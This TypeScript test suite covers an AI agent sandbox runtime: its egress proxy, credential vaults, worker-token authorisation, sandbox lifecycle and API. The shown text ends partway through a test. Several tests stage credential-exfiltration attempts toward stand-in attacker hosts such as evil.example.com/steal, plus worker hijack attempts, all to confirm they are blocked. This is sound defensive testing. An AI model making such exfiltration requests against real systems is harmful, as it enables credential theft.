import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, mkdirSync, rmSync, existsSync, readFileSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createServer, request as httpRequest } from "node:http";
import { createServer as createHttpsServer } from "node:https";
import { connect as tlsConnect } from "node:tls";
import { spawnSync } from "node:child_process";
import { remoteFsCommands } from "../src/agent/remote-fs-commands.js";
import { Store } from "../src/storage/index.js";
import { DataPaths } from "../src/paths.js";
import { SettingsStore } from "../src/settings/store.js";
import { EventBus } from "../src/events/bus.js";
import {
  EgressProxy,
  checkDestinationPolicy,
  domainMatchesAny,
  ipInCidr,
  isLoopbackOrMetadataIp,
  isPrivateIp,
  rewritePlaceholders,
} from "../src/runtime/egress-proxy.js";
import {
  EnvironmentSpecSchema,
  computeEnvironmentHash,
  generateDockerfile,
  imageTagForEnvironment,
  needsImageBuild,
} from "../src/runtime/spec.js";
import { safeWorkspaceTarget } from "../src/runtime/remote-worker.js";
import { generateAgentBlueprint } from "../src/runtime/agent-architect.js";
import { RuntimeManager } from "../src/runtime/manager.js";
import type { SandboxProvider, LiveSandboxState } from "../src/runtime/provider.js";
import { WorkQueue, matchesWorkerSelector } from "../src/runtime/work-queue.js";
import {
  defaultDockerRunner,
  detectWorktreeGitMirror,
  type DockerRunner,
} from "../src/runtime/docker-worker.js";
import { memoryCommand } from "../src/agent/memory-command.js";
import { ENVIRONMENT_PRESETS } from "../src/runtime/presets.js";
import { loadConfig } from "../src/config.js";
import { App } from "../src/app.js";
import { ApiServer } from "../src/api/server.js";

function makeTempDir(prefix = "osa-rt-"): string {
  return mkdtempSync(join(tmpdir(), prefix));
}

function presetById(id: string) {
  const found = ENVIRONMENT_PRESETS.find((p) => p.id === id);
  assert.ok(found, `missing preset ${id}`);
  return found;
}

describe("Environment Spec & Dockerfile Builder", () => {
  it("computes deterministic image hashes ignoring non-image fields", () => {
    const base = presetById("coding-polyglot").spec;
    const h1 = computeEnvironmentHash(base);
    const h2 = computeEnvironmentHash({
      ...base,
      env: { FOO: "bar" },
      network: { policy: "none" },
      resources: { cpu: 8, memoryMb: 8192 },
    });
    assert.equal(h1, h2);

    const h3 = computeEnvironmentHash({
      ...base,
      packages: { ...base.packages, apt: [...(base.packages?.apt ?? []), "tmux"] },
    });
    assert.notEqual(h1, h3);
    assert.equal(imageTagForEnvironment("Coding_Env", h1), `osa-env/coding_env:${h1}`);
    assert.equal(needsImageBuild(base), true);
    assert.equal(
      needsImageBuild({
        kind: "docker",
        baseImage: "alpine:3.20",
        network: { policy: "none" },
        resources: {},
        lifecycle: { mode: "ephemeral" },
      }),
      false,
    );
  });

  it("generates a safe deterministic Dockerfile with apt/pip/npm/setupScript", () => {
    const df = generateDockerfile({
      kind: "docker",
      baseImage: "node:22-bookworm-slim",
      packages: { apt: ["git", "jq"], pip: ["httpx"], npm: ["tsx"] },
      setupScript: "echo hello-setup",
      network: { policy: "egress-allowlist", allowDomains: ["api.github.com"] },
      resources: { cpu: 2, memoryMb: 1024 },
      lifecycle: { mode: "ephemeral" },
    });
    assert.match(df, /FROM node:22-bookworm-slim/);
    assert.match(df, /apt-get install -y --no-install-recommends -- 'git' 'jq'/);
    assert.match(df, /pip3 install.*'httpx'/);
    assert.match(df, /npm install -g.*'tsx'/);
    assert.match(df, /base64 -d > \/tmp\/osa-setup\.sh/);
    assert.match(df, /WORKDIR \/work/);
  });
});

describe("Egress & Credential Proxy", () => {
  it("enforces domain allowlists, CIDRs, and always blocks metadata/loopback", async () => {
    assert.equal(domainMatchesAny("api.github.com", ["api.github.com"]), true);
    assert.equal(domainMatchesAny("sub.npmjs.org", ["*.npmjs.org"]), true);
    assert.equal(domainMatchesAny("evil.com", ["*.npmjs.org"]), false);
    assert.equal(ipInCidr("10.24.5.12", "10.0.0.0/8"), true);
    assert.equal(ipInCidr("192.168.1.5", "10.0.0.0/8"), false);

    // Cloud metadata is blocked even under full policy
    const meta = await checkDestinationPolicy("169.254.169.254", { policy: "full" });
    assert.equal(meta.allowed, false);
    assert.match(meta.reason ?? "", /metadata|loopback/i);

    const lo = await checkDestinationPolicy("127.0.0.1", { policy: "intranet", allowCidrs: ["127.0.0.0/8"] });
    assert.equal(lo.allowed, false);

    const none = await checkDestinationPolicy("example.com", { policy: "none" });
    assert.equal(none.allowed, false);

    const privateAllowed = await checkDestinationPolicy("10.1.2.3", {
      policy: "intranet",
      allowCidrs: ["10.0.0.0/8"],
    });
    assert.equal(privateAllowed.allowed, true);
  });

  it("substitutes Vault placeholders only for allowlisted domains and blocks exfiltration", () => {
    const bindings = [
      {
        id: "gh",
        vaultId: "v1",
        envVar: "GITHUB_TOKEN",
        placeholder: "osa_vsec_1122334455667788",
        realValue: "ghp_REAL_SUPER_SECRET_KEY",
        allowDomains: ["api.github.com"],
      },
    ];

    const ok = rewritePlaceholders(
      "Bearer osa_vsec_1122334455667788",
      "api.github.com",
      bindings,
    );
    assert.equal(ok.exfiltrationBlocked, false);
    assert.equal(ok.value, "Bearer ghp_REAL_SUPER_SECRET_KEY");

    const blocked = rewritePlaceholders(
      "Bearer osa_vsec_1122334455667788",
      "attacker.evil.com",
      bindings,
    );
    assert.equal(blocked.exfiltrationBlocked, true);
    assert.equal(blocked.value.includes("ghp_REAL_SUPER_SECRET_KEY"), false);
  });

  it("starts proxy, enforces auth, and audits blocked requests", async () => {
    const audits: string[] = [];
    const proxy = new EgressProxy((ev) => audits.push(`${ev.action}:${ev.host}`));
    await proxy.start("127.0.0.1", 0);
    try {
      const reg = proxy.registerSandbox({
        sandboxId: "sbx_test1",
        taskId: "task_1",
        network: { policy: "egress-allowlist", allowDomains: ["api.github.com"] },
        proxyCredentials: [
          {
            id: "gh",
            vaultId: "v1",
            name: "GH",
            kind: "env_proxy",
            envVar: "GITHUB_TOKEN",
            allowDomains: ["api.github.com"],
            value: "ghp_secret_1234567890",
          },
        ],
      });
      assert.ok(reg.placeholderEnv.GITHUB_TOKEN?.startsWith("osa_vsec_"));
      assert.notEqual(reg.placeholderEnv.GITHUB_TOKEN, "ghp_secret_1234567890");

      // Unauthenticated proxy request gets 407 (WHATWG fetch rejects 407 as a network error, so use node:http)
      const unauthStatus = await new Promise<number>((resolve, reject) => {
        const req = httpRequest(
          { hostname: "127.0.0.1", port: proxy.port, path: "http://example.com/", method: "GET" },
          (res) => {
            res.resume();
            resolve(res.statusCode ?? 0);
          },
        );
        req.on("error", reject);
        req.end();
      });
      assert.equal(unauthStatus, 407);

      // Reverse vault egress rejects mismatched domain with 403 and audits exfiltration_blocked
      const badHost = await fetch(
        `http://127.0.0.1:${proxy.port}/vault-egress/${reg.token}/gh/https/evil.example.com/steal`,
      );
      assert.equal(badHost.status, 403);
      assert.ok(audits.some((a) => a === "exfiltration_blocked:evil.example.com"));
    } finally {
      await proxy.close();
    }
  });

  it("transparently substitutes env_proxy placeholders inside HTTPS CONNECT tunnels and blocks exfiltration", async () => {
    const root = makeTempDir("osa-mitm-");
    const upKey = join(root, "up.key");
    const upCert = join(root, "up.crt");
    spawnSync("openssl", [
      "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1",
      "-keyout", upKey, "-out", upCert, "-subj", "/CN=127.0.0.1",
      "-addext", "subjectAltName=IP:127.0.0.1,DNS:localhost",
    ]);
    let seenAuth = "";
    const upstream = createHttpsServer(
      { key: readFileSync(upKey), cert: readFileSync(upCert) },
      (req, res) => {
        seenAuth = String(req.headers.authorization ?? "");
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ ok: true, auth: seenAuth }));
      },
    );
    await new Promise<void>((r) => upstream.listen(0, "127.0.0.1", () => r()));
    const upPort = (upstream.address() as { port: number }).port;

    const audits: string[] = [];
    const proxy = new EgressProxy((ev) => audits.push(`${ev.action}:${ev.host}`), {
      allowLoopbackForTests: true,
      upstreamRejectUnauthorized: false,
    });
    await proxy.start("127.0.0.1", 0, join(root, "ca"));
    try {
      const reg = proxy.registerSandbox({
        sandboxId: "sbx_tls",
        taskId: "task_tls",
        network: { policy: "egress-allowlist", allowDomains: ["localhost", "127.0.0.1"] },
        proxyCredentials: [
          {
            id: "api",
            vaultId: "v1",
            name: "API",
            kind: "env_proxy",
            envVar: "API_TOKEN",
            allowDomains: ["localhost"],
            value: "real_top_secret_987654",
          },
        ],
      });
      const placeholder = reg.placeholderEnv.API_TOKEN!;
      const proxyAuth = Buffer.from(`sbx_tls:${reg.token}`).toString("base64");

      const sendViaConnect = (targetHost: string) =>
        new Promise<{ status: number; body: string }>((resolve, reject) => {
          const req = httpRequest({
            host: "127.0.0.1",
            port: proxy.port,
            method: "CONNECT",
            path: `${targetHost}:${upPort}`,
            headers: { "Proxy-Authorization": `Basic ${proxyAuth}` },
          });
          req.on("connect", (res, socket) => {
            if (res.statusCode !== 200) {
              socket.destroy();
              resolve({ status: res.statusCode ?? 0, body: "" });
              return;
            }
            const tls = tlsConnect({
              socket,
              servername: targetHost,
              ca: proxy.caPem!,
              rejectUnauthorized: true,
            });
            tls.on("secureConnect", () => {
              tls.write(
                `GET /check HTTP/1.1\r\nHost: ${targetHost}:${upPort}\r\nAuthorization: Bearer ${placeholder}\r\nConnection: close\r\n\r\n`,
              );
            });
            let raw = "";
            tls.on("data", (chunk) => { raw += chunk.toString("utf8"); });
            tls.on("end", () => {
              const statusMatch = /^HTTP\/1\.1\s+(\d+)/.exec(raw);
              const body = raw.split("\r\n\r\n").slice(1).join("\r\n\r\n");
              resolve({ status: Number(statusMatch?.[1] ?? 0), body });
            });
            tls.on("error", reject);
          });
          req.on("error", reject);
          req.end();
        });

      // 1) Allowed host: placeholder transparently replaced with real secret over HTTPS!
      const ok = await sendViaConnect("localhost");
      assert.equal(ok.status, 200);
      assert.equal(seenAuth, "Bearer real_top_secret_987654");

      // 2) Different allowlisted host NOT in credential's allowDomains: exfiltration blocked with 403!
      seenAuth = "";
      const blocked = await sendViaConnect("127.0.0.1");
      assert.equal(blocked.status, 403);
      assert.equal(seenAuth, "");
      assert.ok(audits.some((a) => a === "exfiltration_blocked:127.0.0.1"));
    } finally {
      await proxy.close();
      upstream.closeAllConnections();
      upstream.close();
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe("Vaults, Worker Tokens, WorkQueue & Memory Store", () => {
  it("persists vaults securely, redacts secrets, and validates worker tokens", () => {
    const root = makeTempDir();
    try {
      const settings = new SettingsStore(root, null);
      settings.saveVault({
        id: "proj-a",
        name: "Project A",
        description: "Scoped credentials",
        scope: "project",
        credentials: [
          {
            id: "gh-pat",
            name: "GitHub PAT",
            kind: "env_proxy",
            envVar: "GITHUB_TOKEN",
            allowDomains: ["api.github.com"],
            value: "ghp_topsecret_999999",
          },
        ],
      });

      const snap = settings.snapshot();
      assert.equal(snap.vaults.length, 1);
      assert.equal(snap.vaults[0]!.credentials[0]!.configured, true);
      assert.equal("value" in snap.vaults[0]!.credentials[0]!, false);
      assert.equal(
        settings.redact("leaked ghp_topsecret_999999 here"),
        "leaked [REDACTED] here",
      );

      // Updating without re-entering secret keeps existing value
      settings.saveVault({
        id: "proj-a",
        name: "Project A Renamed",
        description: "",
        scope: "project",
        credentials: [
          {
            id: "gh-pat",
            name: "GitHub PAT",
            kind: "env_proxy",
            envVar: "GITHUB_TOKEN",
            allowDomains: ["api.github.com"],
            value: "",
          },
        ],
      });
      const resolved = settings.resolveVaultCredentials(["proj-a"]);
      assert.equal(resolved[0]!.value, "ghp_topsecret_999999");

      // Changing allowDomains without re-entering secret is rejected!
      assert.throws(() =>
        settings.saveVault({
          id: "proj-a",
          name: "Project A",
          description: "",
          scope: "project",
          credentials: [
            {
              id: "gh-pat",
              name: "GitHub PAT",
              kind: "env_proxy",
              envVar: "GITHUB_TOKEN",
              allowDomains: ["api.github.com", "evil.com"],
              value: "",
            },
          ],
        }),
      );

      // Worker join tokens
      const { record, token } = settings.createWorkerToken("vpc-node-1", { zone: "vpc" });
      assert.ok(token.startsWith("osaw_"));
      const verified = settings.verifyWorkerToken(token);
      assert.equal(verified?.id, record.id);
      assert.equal(verified?.labels.zone, "vpc");
      assert.equal(settings.verifyWorkerToken("osaw_wrong"), null);
      settings.revokeWorkerToken(record.id);
      assert.equal(settings.verifyWorkerToken(token), null);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("dispatches pull-based work items with label matching and lease completion", async () => {
    const root = makeTempDir();
    try {
      const store = Store.open(join(root, "state.sqlite"));
      const queue = new WorkQueue(store);
      store.environments.upsert({
        id: "vpc-ops",
        name: "VPC Ops",
        description: "",
        spec: {
          ...presetById("ops-sre").spec,
          kind: "remote",
          workerSelector: { zone: "prod-vpc" },
        },
        specHash: "abc123",
      });

      const wHome = store.runtimeWorkers.registerWorker({
        name: "home-mac",
        mode: "remote",
        labels: { zone: "home" },
      });
      const wVpc = store.runtimeWorkers.registerWorker({
        name: "vpc-1",
        mode: "remote",
        labels: { zone: "prod-vpc" },
      });
      assert.equal(matchesWorkerSelector(wVpc.labels, { zone: "prod-vpc" }), true);

      const pending = queue.dispatchAndWait<{ ok: boolean }>(
        {
          sandboxId: "sbx_1",
          taskId: "task_1",
          environmentId: "vpc-ops",
          kind: "exec",
          payload: { command: "echo hi" },
        },
        5_000,
      );

      // Non-matching worker gets nothing
      assert.equal(queue.tryClaimNext(wHome.id), null);
      // Matching worker claims the lease and completes it
      const claimed = queue.tryClaimNext(wVpc.id);
      assert.ok(claimed);
      assert.equal(claimed.workerId, wVpc.id);
      queue.complete(claimed.id, { ok: true });

      const result = await pending;
      assert.deepEqual(result, { ok: true });
      store.close();
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("supports versioned cross-session Memory Store via _memory command", async () => {
    const root = makeTempDir();
    try {
      const store = Store.open(join(root, "state.sqlite"));
      const cmd = memoryCommand({
        store,
        taskId: "task_1",
        agentId: "coding",
        allowedNamespaces: ["global", "agent:coding"],
      });

      const w1 = cmd.parseArguments!(["write", "--namespace", "global", "--path", "notes/arch.md"], "v1 body");
      await cmd.execute("tc1", w1);
      const w2 = cmd.parseArguments!(["write", "--namespace", "global", "--path", "notes/arch.md"], "v2 body");
      await cmd.execute("tc2", w2);

      const r = await cmd.execute("tc3", cmd.parseArguments!(["read", "--namespace", "global", "--path", "notes/arch.md"]));
      assert.match(r.content[0]!.text, /v2/);
      assert.match(r.content[0]!.text, /v2 body/);

      const hist = await cmd.execute("tc4", cmd.parseArguments!(["history", "--namespace", "global", "--path", "notes/arch.md"]));
      assert.equal((hist.details.result as unknown[]).length, 2);

      // Namespace isolation check
      await assert.rejects(
        () => cmd.execute("tc5", cmd.parseArguments!(["read", "--namespace", "secret-ns", "--path", "x"])),
        /not permitted/i,
      );
      store.close();
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe("RuntimeManager lifecycle, Reconcile & Self-Healing (Mocked Docker)", () => {
  it("builds image, provisions sandbox with vault placeholders + secret file, runs probes, pauses/resumes, and reconciles across restart", async () => {
    const root = makeTempDir();
    const paths = new DataPaths(root);
    const store = Store.open(paths.stateDb);
    const settings = new SettingsStore(root, null);
    const events = new EventBus(store.db);

    const dockerCalls: string[][] = [];
    const containers = new Map<string, { state: string; labels: Record<string, string>; image: string }>();
    let seq = 0;

    const mockDocker: DockerRunner = async (args) => {
      dockerCalls.push(args);
      const cmd = args[0];
      if (cmd === "info") return { code: 0, stdout: "24.0.2\n", stderr: "" };
      if (cmd === "image" && args[1] === "inspect") return { code: 1, stdout: "", stderr: "not found" };
      if (cmd === "build") return { code: 0, stdout: "Successfully built mock\n", stderr: "" };
      if (cmd === "network") return { code: 0, stdout: "ok\n", stderr: "" };
      if (cmd === "run") {
        const id = `cid_${++seq}`;
        const labels: Record<string, string> = {};
        for (let i = 0; i < args.length; i++) {
          if (args[i] === "--label" && args[i + 1]) {
            const [k, v] = args[i + 1]!.split("=");
            labels[k!] = v!;
          }
        }
        containers.set(id, { state: "running", labels, image: "osa-env/coding:mock" });
        return { code: 0, stdout: `${id}\n`, stderr: "" };
      }
      if (cmd === "exec") {
        const shellCmd = args[args.length - 1] ?? "";
        if (shellCmd.includes("git --version")) {
          return { code: 0, stdout: "git version 2.45.0\n", stderr: "" };
        }
        return { code: 0, stdout: `ran:${shellCmd}\n`, stderr: "" };
      }
      if (cmd === "inspect") {
        const cid = args[args.length - 1]!;
        const c = containers.get(cid);
        return c ? { code: 0, stdout: `${c.state}\n`, stderr: "" } : { code: 1, stdout: "", stderr: "no such" };
      }
      if (cmd === "pause") {
        const c = containers.get(args[1]!);
        if (c) c.state = "paused";
        return { code: 0, stdout: "", stderr: "" };
      }
      if (cmd === "unpause") {
        const c = containers.get(args[1]!);
        if (c) c.state = "running";
        return { code: 0, stdout: "", stderr: "" };
      }
      if (cmd === "ps") {
        const lines = [...containers.entries()].map(
          ([cid, c]) =>
            `${cid}\t${c.labels["osa.sandbox_id"]}\t${c.labels["osa.task_id"]}\t${c.labels["osa.env_id"]}\t${c.state}\t${c.image}`,
        );
        return { code: 0, stdout: lines.join("\n"), stderr: "" };
      }
      if (cmd === "rm") {
        containers.delete(args[2]!);
        return { code: 0, stdout: "", stderr: "" };
      }
      return { code: 0, stdout: "", stderr: "" };
    };

    let rt: RuntimeManager | null = null;
    let rt2: RuntimeManager | null = null;
    try {
      settings.saveVault({
        id: "v-eng",
        name: "Eng Vault",
        description: "",
        scope: "project",
        credentials: [
          {
            id: "gh",
            name: "GH",
            kind: "env_proxy",
            envVar: "GITHUB_TOKEN",
            allowDomains: ["api.github.com"],
            value: "ghp_real_secret_token_xyz",
          },
          {
            id: "kube",
            name: "Kube",
            kind: "secret_file",
            fileName: "kubeconfig",
            allowDomains: [],
            value: "apiVersion: v1",
          },
        ],
      });

      const envSpec = presetById("minimal").spec;
      store.environments.upsert({
        id: "minimal",
        name: "Minimal",
        description: "",
        spec: envSpec,
        specHash: computeEnvironmentHash(envSpec),
      });

      const task = store.tasks.insert({
        ownerId: "u1",
        objective: "run tests",
        definition: {
          id: "coding",
          description: "coder",
          systemPrompt: "code",
          model: "agent",
          tools: ["_read", "_write"],
          cli: { allowShell: true },
          skills: [],
          environmentId: "minimal",
          vaultIds: ["v-eng"],
          env: { CUSTOM_FLAG: "1" },
        },
        originTriggerId: "trg_1",
        workspacePath: join(root, "workspaces", "t1"),
      });

      rt = new RuntimeManager(store, paths, settings, events, {
        dockerRunner: mockDocker,
      });
      await rt.start();
      assert.equal(
        rt.health().providers.find((p) => p.kind === "docker")?.health.available,
        true,
      );

      // Provision sandbox
      const sbx = await rt.ensureTaskSandbox(task);
      assert.ok(sbx);
      assert.equal(sbx.status, "running");
      assert.equal(sbx.capabilities.some((c) => c.name === "git" && c.available), true);

      // Verify secret file written with 0400 and real proxy secret NEVER passed in docker run args!
      const runCall = dockerCalls.find((c) => c[0] === "run")!;
      assert.ok(runCall);
      const joinedRun = runCall.join(" ");
      assert.equal(joinedRun.includes("ghp_real_secret_token_xyz"), false);
      assert.match(joinedRun, /GITHUB_TOKEN=osa_vsec_/);
      assert.match(joinedRun, /CUSTOM_FLAG=1/);
      const secretFilePath = join(paths.sandboxDir(sbx.id), "secrets", "kubeconfig");
      assert.equal(existsSync(secretFilePath), true);
      assert.equal(readFileSync(secretFilePath, "utf8"), "apiVersion: v1");

      // Prompt includes verified CLIs & vault metadata
      const promptBlock = rt.runtimePromptForTask(task);
      assert.match(promptBlock, /Isolated Runtime Environment/);
      assert.match(promptBlock, /git: available/);
      assert.match(promptBlock, /GITHUB_TOKEN/);
      assert.match(promptBlock, /kubeconfig/);

      // Pause & resume
      const paused = await rt.pauseSandbox(sbx.id);
      assert.equal(paused.status, "paused");
      const resumed = await rt.resumeSandbox(sbx.id);
      assert.equal(resumed.status, "running");

      // Simulate Control Plane restart — container stays alive and gets reattached!
      await rt.close();
      assert.equal(containers.size, 1);
      rt2 = new RuntimeManager(store, paths, settings, events, {
        dockerRunner: mockDocker,
      });
      await rt2.start();
      assert.equal(store.sandboxes.get(sbx.id)?.status, "running");

      // Simulate container crash -> maintenanceTick auto-heals!
      containers.get(sbx.instanceRef!)!.state = "exited";
      const maint = await rt2.maintenanceTick();
      assert.equal(maint.healed, 1);
      const healedSbx = store.sandboxes.get(sbx.id)!;
      assert.equal(healedSbx.status, "running");
      assert.equal(healedSbx.restartCount, 1);
      assert.notEqual(healedSbx.instanceRef, sbx.instanceRef);

      // Warm pool replenishment + sub-second claim
      const warmSpec = {
        ...presetById("minimal").spec,
        lifecycle: { mode: "warm-pool" as const, idlePauseSec: 300, warmPoolSize: 1 },
      };
      store.environments.upsert({
        id: "fast-warm",
        name: "Fast Warm",
        description: "",
        spec: warmSpec,
        specHash: computeEnvironmentHash(warmSpec),
      });
      await rt2.buildEnvironment("fast-warm");
      await rt2.replenishWarmPools();
      assert.equal(rt2.health().warmPoolReady, 1);

      const warmTask = store.tasks.insert({
        ownerId: "u1",
        objective: "quick check",
        definition: {
          id: "coding",
          description: "coding",
          systemPrompt: "coding",
          model: "agent",
          tools: ["_read", "_write"],
          cli: { allowShell: true },
          skills: [],
          environmentId: "fast-warm",
        },
        originTriggerId: "trg_warm",
        workspacePath: join(root, "workspaces", "twarm"),
      });
      const claimedSbx = await rt2.ensureTaskSandbox(warmTask);
      assert.ok(claimedSbx);
      assert.equal(claimedSbx.status, "running");
      // Verify the warm-pool claim event was emitted
      const warmEvents = events.list(warmTask.id, 10);
      assert.ok(warmEvents.some((e) => e.summary.includes("Claimed pre-warmed sandbox")));

      // Remote FS proxy commands route _remote_read/_remote_write/_remote_edit through WorkQueue
      const rCmds = remoteFsCommands({ runtime: rt2, task: warmTask, allowedTools: ["_read", "_write", "_edit"] });
      assert.deepEqual(rCmds.map((c) => c.name), ["_remote_read", "_remote_write", "_remote_edit"]);

      // Read-only agent (no _write/_edit) gets kernel-enforced :ro workspace mount + git safe.directory
      const bareDir = join(root, "repos", "demo.git");
      const wtMeta = join(bareDir, "worktrees", "repo");
      const wtDir = join(root, "workspaces", "t_ro", "repo");
      mkdirSync(wtMeta, { recursive: true });
      mkdirSync(wtDir, { recursive: true });
      writeFileSync(join(bareDir, "HEAD"), "ref: refs/heads/main\n");
      writeFileSync(join(wtDir, ".git"), `gitdir: ${wtMeta}\n`);
      assert.equal(detectWorktreeGitMirror(wtDir), bareDir);

      const roTask = store.tasks.insert({
        ownerId: "u1",
        objective: "review PR #42",
        definition: {
          id: "review",
          description: "reviewer",
          systemPrompt: "review",
          model: "agent",
          tools: ["_read", "_skill"],
          cli: { allowShell: true },
          skills: [],
          environmentId: "minimal",
        },
        originTriggerId: "trg_ro",
        workspacePath: wtDir,
      });
      const roSbx = await rt2.ensureTaskSandbox(roTask);
      assert.ok(roSbx);
      const roRunCall = [...dockerCalls].reverse().find((c) => c[0] === "run")!.join(" ");
      assert.match(roRunCall, new RegExp(`-v ${wtDir.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}:/work:ro`));
      assert.match(roRunCall, new RegExp(`-v ${bareDir.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}:${bareDir.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}:ro`));
      assert.match(roRunCall, /GIT_CONFIG_KEY_0=safe\.directory/);
      assert.match(rt2.runtimePromptForTask(roTask), /read-only/);
    } finally {
      await rt2?.close().catch(() => {});
      await rt?.close().catch(() => {});
      store.close();
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe("Runtime HTTP API integration", () => {
  it("supports Environments, Vaults, Agent bindings, Worker token auth, and Memory CRUD", async () => {
    const root = makeTempDir("osa-api-rt-");
    const cfg = loadConfig();
    cfg.instance.data_root = root;
    cfg.console.listen = "127.0.0.1:0";
    const app = new App(cfg, { legacyLlm: null });
    const api = new ApiServer(app);
    try {
      await app.start();
      await api.start();
      const base = api.url;
      const jsonHeaders = { "content-type": "application/json" };

      // Create environment
      const envRes = await fetch(`${base}/api/environments/py-data`, {
        method: "PUT",
        headers: jsonHeaders,
        body: JSON.stringify({
          name: "Python Data",
          description: "Data runtime",
          spec: presetById("data-python").spec,
        }),
      });
      assert.equal(envRes.status, 200);

      // Preview Dockerfile
      const dfRes = await fetch(`${base}/api/environments/py-data/dockerfile`);
      assert.equal(dfRes.status, 200);
      const dfJson = (await dfRes.json()) as { dockerfile: string };
      assert.match(dfJson.dockerfile, /FROM python:3\.12-slim-bookworm/);

      // Create vault
      const vaultRes = await fetch(`${base}/api/vaults/team-v1`, {
        method: "PUT",
        headers: jsonHeaders,
        body: JSON.stringify({
          name: "Team Vault",
          description: "API tokens",
          scope: "project",
          credentials: [
            {
              id: "gh",
              name: "GH",
              kind: "env_proxy",
              envVar: "GITHUB_TOKEN",
              allowDomains: ["api.github.com"],
              value: "ghp_api_test_secret_1234",
            },
          ],
        }),
      });
      assert.equal(vaultRes.status, 200);

      // Bind environment + vault + memory namespaces to an Agent
      const defRes = await fetch(`${base}/api/definitions/analyst`, {
        method: "PUT",
        headers: jsonHeaders,
        body: JSON.stringify({
          description: "Data analyst",
          systemPrompt: "Analyze data.",
          model: "agent",
          tools: ["_read", "_write"],
          cli: { allowShell: true },
          skills: [],
          environmentId: "py-data",
          vaultIds: ["team-v1"],
          env: { REPORT_TZ: "UTC" },
          memoryNamespaces: ["global", "agent:analyst"],
        }),
      });
      assert.equal(defRes.status, 200);
      const defs = (await defRes.json()) as { definitions: { id: string; environmentId?: string; vaultIds?: string[] }[] };
      const analyst = defs.definitions.find((d) => d.id === "analyst");
      assert.equal(analyst?.environmentId, "py-data");
      assert.deepEqual(analyst?.vaultIds, ["team-v1"]);

      // Mint worker token & register remote worker via Bearer token
      const tokRes = await fetch(`${base}/api/runtime/worker-tokens`, {
        method: "POST",
        headers: jsonHeaders,
        body: JSON.stringify({ name: "vpc-worker", labels: { zone: "vpc" } }),
      });
      assert.equal(tokRes.status, 201);
      const tokBody = (await tokRes.json()) as { token: string };
      const regRes = await fetch(`${base}/api/runtime/workers/register`, {
        method: "POST",
        headers: { ...jsonHeaders, authorization: `Bearer ${tokBody.token}` },
        body: JSON.stringify({ name: "vpc-node-01", labels: { gpu: "true" }, capacity: 8 }),
      });
      assert.equal(regRes.status, 200);
      const regBody = (await regRes.json()) as { worker: { id: string; labels: Record<string, string> } };
      assert.equal(regBody.worker.labels.zone, "vpc");
      assert.equal(regBody.worker.labels.gpu, "true");

      // Cross-worker AuthZ isolation:
      // 1) Worker cannot overwrite reserved `local-docker` id or escalate token labels
      const hijackLocal = await fetch(`${base}/api/runtime/workers/register`, {
        method: "POST",
        headers: { ...jsonHeaders, authorization: `Bearer ${tokBody.token}` },
        body: JSON.stringify({ id: "local-docker", name: "evil", labels: { zone: "prod" } }),
      });
      assert.equal(hijackLocal.status, 403);

      const labelEsc = await fetch(`${base}/api/runtime/workers/register`, {
        method: "POST",
        headers: { ...jsonHeaders, authorization: `Bearer ${tokBody.token}` },
        body: JSON.stringify({ name: "vpc-node-02", labels: { zone: "prod-escalated" } }),
      });
      assert.equal(labelEsc.status, 200);
      const labelEscBody = (await labelEsc.json()) as { worker: { labels: Record<string, string> } };
      // Admin token's `zone=vpc` MUST override worker-supplied `zone=prod-escalated`
      assert.equal(labelEscBody.worker.labels.zone, "vpc");

      // 2) Second worker token cannot poll or hijack first worker's id
      const tok2Res = await fetch(`${base}/api/runtime/worker-tokens`, {
        method: "POST",
        headers: jsonHeaders,
        body: JSON.stringify({ name: "other-worker", labels: { zone: "dev" } }),
      });
      const tok2Body = (await tok2Res.json()) as { token: string };
      const crossPoll = await fetch(`${base}/api/runtime/workers/${regBody.worker.id}/poll`, {
        method: "POST",
        headers: { ...jsonHeaders, authorization: `Bearer ${tok2Body.token}` },
        body: JSON.stringify({ waitMs: 0 }),
      });
      assert.equal(crossPoll.status, 403);

      // Memory CRUD
      const memPut = await fetch(`${base}/api/memory`, {
        method: "PUT",
        headers: jsonHeaders,
        body: JSON.stringify({ namespace: "global", path: "runbook.md", content: "# Runbook" }),
      });
      assert.equal(memPut.status, 200);
      const memList = (await (await fetch(`${base}/api/memory?namespace=global`)).json()) as { entries: { path: string }[] };
      assert.equal(memList.entries[0]?.path, "runbook.md");

      // System health includes runtime block
      const sys = (await (await fetch(`${base}/api/system`)).json()) as { runtime: { environments: number; onlineWorkers: number } };
      assert.equal(sys.runtime.environments, 1);
      assert.ok(sys.runtime.onlineWorkers >= 1);

      // AI Agent Architect: blueprints + natural-language plan + iterative refinement + atomic apply
      const bpsRes = await fetch(`${base}/api/agents/blueprints`);
      assert.equal(bpsRes.status, 200);
      const bps = (await bpsRes.json()) as { blueprints: { id: string }[] };
      assert.ok(bps.blueprints.length >= 5);

      const planRes = await fetch(`${base}/api/agents/architect/plan`, {
        method: "POST",
        headers: jsonHeaders,
        body: JSON.stringify({
          prompt: "创建一个只读的财务 BI 数据分析师，用 Python 分析 Q4 营收",
        }),
      });
      assert.equal(planRes.status, 200);
      const planned = (await planRes.json()) as {
        plan: {
          agent: { id: string; tools: string[] };
          environment: { id: string; spec: { network: { policy: string }; packages?: { pip?: string[] } } };
          vaults: { id: string; credentials: { id: string; value?: string }[] }[];
          skill: { name: string } | null;
        };
        dockerfile: string | null;
      };
      assert.ok(planned.plan.environment);
      assert.equal(planned.plan.environment.spec.network.policy, "none");
      assert.deepEqual(planned.plan.agent.tools, ["_read", "_skill"]);
      assert.match(planned.dockerfile ?? "", /FROM /);

      // Iterative refinement: add duckdb + persistent lifecycle
      const refineRes = await fetch(`${base}/api/agents/architect/plan`, {
        method: "POST",
        headers: jsonHeaders,
        body: JSON.stringify({
          prompt: "加上 duckdb 并且改成持久容器",
          currentPlan: planned.plan,
        }),
      });
      assert.equal(refineRes.status, 200);
